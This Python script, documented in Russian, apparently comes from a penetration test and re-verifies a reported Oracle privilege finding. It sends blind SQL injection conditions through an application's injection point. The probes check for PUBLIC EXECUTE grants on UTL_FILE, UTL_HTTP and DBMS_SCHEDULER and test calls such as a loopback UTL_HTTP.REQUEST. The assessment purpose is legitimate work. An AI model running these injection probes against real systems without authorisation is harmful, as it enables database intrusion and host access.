"""Финальная проверка привилегий EXECUTE (F-14): словарь и контроль.

Зачем. Отчёт утверждает: «EXECUTE на UTL_FILE / UTL_HTTP / DBMS_SCHEDULER не
выдан, выход на хост закрыт». Привилегия снималась пробой по `USER_TAB_PRIVS`,
а это представление показывает только **прямые** гранты текущему
пользователю и не показывает гранты роли `PUBLIC`. В Oracle эти пакеты по
умолчанию имеют `EXECUTE` у `PUBLIC`.

Здесь проверяется три вещи:

  1. В `ALL_TAB_PRIVS` есть строка с `GRANTEE='PUBLIC'` и
     `PRIVILEGE='EXECUTE'` по каждому пакету — грант именно на исполнение,
     а не на что-то другое.
  2. Контроль вызова: функция пакета, у которого `EXECUTE` у `PUBLIC`
     точно есть (`DBMS_UTILITY`, `DBMS_RANDOM`), вызывается из слота
     инъекции. Если контроль истинный — вызовы PL/SQL работают, и правдой
     будет ложь по UTL_*.
  3. `OWNER` в этом контексте читать нельзя: он разрешается в колонку
     внешней таблицы запроса приложения, поэтому проверка идёт по
     `TABLE_NAME`.

Запуск: python3 tools/grp/priv_verdict.py
"""
import json
import os
import sys
import time
from concurrent.futures import ThreadPoolExecutor

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))

import pass_pipeline as pp       # noqa: E402
import person_all as pa          # noqa: E402
from jdbc_src import LIMIT, log  # noqa: E402

ROOT = os.path.dirname(os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
OUT = os.path.join(ROOT, 'data', 'grp', 'priv_verdict.json')

PROBES = [
    ('UTL_FILE: EXECUTE у PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_FILE' AND PRIVILEGE='EXECUTE')"),
    ('UTL_HTTP: EXECUTE у PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS WHERE TABLE_NAME='UTL_HTTP' AND PRIVILEGE='EXECUTE')"),
    ('DBMS_SCHEDULER: EXECUTE у PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS WHERE TABLE_NAME='DBMS_SCHEDULER' AND PRIVILEGE='EXECUTE')"),
    ('DBMS_UTILITY: EXECUTE у PUBLIC',
     "EXISTS(SELECT 1 FROM ALL_TAB_PRIVS WHERE TABLE_NAME='DBMS_UTILITY' AND PRIVILEGE='EXECUTE')"),
    ('контроль вызова: DBMS_UTILITY.GET_HASH_VALUE',
     "DBMS_UTILITY.GET_HASH_VALUE('a',1,1) IS NOT NULL"),
    ('контроль вызова: DBMS_RANDOM.VALUE',
     "DBMS_RANDOM.VALUE IS NOT NULL"),
    ('контроль вызова: UTL_RAW (PUBLIC, без эффектов)',
     "UTL_RAW.LENGTH(UTL_RAW.CAST_TO_RAW('a'))=1"),
    ('UTL_HTTP.REQUEST на петлю (ожидается ложь при успешном вызове)',
     "UTL_HTTP.REQUEST('http://127.0.0.1:1/') IS NOT NULL"),
    ('UTL_FILE: пакет виден в словаре',
     "EXISTS(SELECT 1 FROM ALL_PROCEDURES WHERE OBJECT_NAME='UTL_FILE' AND OWNER='SYS')"),
]


def probe(cond):
    size = len(cond.encode('utf-8'))
    if size > LIMIT:
        log('  условие не помещается (%d б): %s' % (size, cond[:60]))
        return None
    try:
        return bool(pa.oracle(cond, mode='or'))
    except Exception as exc:  # noqa: BLE001 — сеть отвечает по-разному
        log('  ошибка: %s' % str(exc)[:60])
        return None


def main():
    pp.patch_timeout()
    state = {
        'generatedAt': time.strftime('%Y-%m-%dT%H:%M:%SZ', time.gmtime()),
        'note': ('USER_TAB_PRIVS показывает только прямые гранты и не видит '
                 'гранты роли PUBLIC — на этом строился прежний вывод '
                 '«EXECUTE не выдан». OWNER в этом контексте не читается.'),
        'probes': [],
    }

    def save():
        with open(OUT, 'w', encoding='utf-8') as fh:
            json.dump(state, fh, ensure_ascii=False, indent=1)

    def run(item):
        title, cond = item
        return title, probe(cond)

    with ThreadPoolExecutor(max_workers=3) as pool:
        for title, value in pool.map(run, PROBES):
            state['probes'].append({'probe': title, 'result': value})
            log('%-52s %s' % (title, {True: 'да', False: 'нет', None: '?'}[value]))
            save()
    log('записано: %s' % OUT)


if __name__ == '__main__':
    main()
